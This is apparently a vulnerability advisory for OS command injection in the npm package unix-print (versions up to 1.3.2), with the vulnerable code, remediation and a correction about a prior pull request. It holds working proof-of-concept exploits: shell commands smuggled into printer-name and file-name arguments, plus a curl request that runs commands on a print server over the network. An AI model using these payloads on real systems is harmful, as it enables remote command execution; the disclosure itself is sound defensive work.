# OS Command Injection in unix-print (npm) <= 1.3.2

- **Package:** unix-print (https://www.npmjs.com/package/unix-print)
- **Repository:** https://github.com/artiebits/unix-print
- **Affected versions:** all versions up to and including 1.3.2 (latest, published 2023-11-24; master is unchanged)
- **Weekly downloads:** ~5,000
- **CWE:** CWE-78 (Improper Neutralization of Special Elements used in an OS Command)
- **CVSS 3.1:** 9.8 — AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (when an application forwards a client-supplied printer name or file name, the usual way print-server/kiosk/Electron apps use the library)
- **CVSS 4.0:** AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N
- **Tarball SHA-256 (1.3.2):** 90942936166313cf0d5508b92231eb1a8e6cfc8920cd828e41b030ab9d33d9b5
- **Discovered by:** Thales Matheus Vasconcelos (GitHub @0xVyper)

## Summary

`print(file, printer, options)` builds a shell command line by string concatenation and runs it with `child_process.exec` (i.e. `/bin/sh -c`):

```ts
// src/print/print.ts
const args = [`'${file}'`];
if (printer) args.push("-d", printer);          // no quoting, no validation
if (options) options.forEach((arg) => args.push(arg));
return execAsync(`lp ${args.join(" ")}`);       // child_process.exec
```

1. **`printer`** is inserted unquoted. Any shell metacharacter (`;`, `|`, `$()`, backticks, `&&`) in the printer name executes arbitrary commands.
2. **`file`** is wrapped in single quotes but single quotes inside the name are not escaped, so a file name such as `report'; id; echo '.pdf` breaks out. The only precondition is that the file exists — e.g. an upload stored under its original name.

The same pattern exists in `getPrinterData` (`lpstat -lp ${printer}`) and `isPrintComplete` (`lpstat -o <printer>` derived from the response, restricted by a regex that still allows `$` and `&`).

The injected command runs even when CUPS/`lp` is not installed, because the shell parses the whole line before `lp` is looked up.

## Proof of concept

```js
const { print } = require("unix-print");
const fs = require("fs");
fs.writeFileSync("doc.txt", "hello\n");
print("doc.txt", "x; id > /tmp/unix-print-poc #").catch(() => {});
// /tmp/unix-print-poc now contains the output of `id`
```

File-name vector:

```js
const name = "report'; id > poc2.out; echo '.pdf";
fs.writeFileSync(name, "x");
print(name).catch(() => {});   // poc2.out contains the output of `id`
```

Observed output (unix-print 1.3.2, Node 23.9, Linux; identifiers redacted):

```
[+] injected command executed, output: uid=1000(user) gid=1000(user) [redacted]
[+] file-name vector executed: uid=1000(user) gid=1000(user) [redacted]
```

### End-to-end over the network

`poc/server.js` is a minimal print API that lets the client choose a printer (`GET /print?printer=...`) and calls `print("label.txt", printer)`. One unauthenticated request runs commands on the server:

```
$ curl -G http://127.0.0.1:18631/print --data-urlencode 'printer=Office_HP; id > /tmp/unix-print-pwned; uname -a >> /tmp/unix-print-pwned #'
queued
$ cat /tmp/unix-print-pwned          # on the server
uid=1000(user) gid=1000(user) [redacted]
Linux [host] 6.14.4-arch1-2 ... x86_64 GNU/Linux
```

The proposed fix (`poc/fixed-print.js`, `execFile` with argv) was run against the same payload: nothing executes.

## Impact

Arbitrary command execution as the user running the Node.js process in any application that lets a client choose the printer or supplies a client-controlled file name (print servers, label/receipt printing APIs, Electron apps exposing printing over IPC).

## Remediation

Use `child_process.execFile("lp", argv)` (no shell) and pass `file`, `-d`, `printer` and each option as separate argv entries — the approach already used by the same author's Windows package `pdf-to-printer`. Apply the same to the `lpstat` calls.

## Prior reports

No advisory in GitHub Advisory Database or OSV (checked 2026-12-17).

Correction (2026-12-22): an earlier version of this report said the repository had no issue or PR about injection. That was wrong. PR #33, opened by another contributor on 2024-08-31, reports the printer-name case and proposes an `execFile` fix.
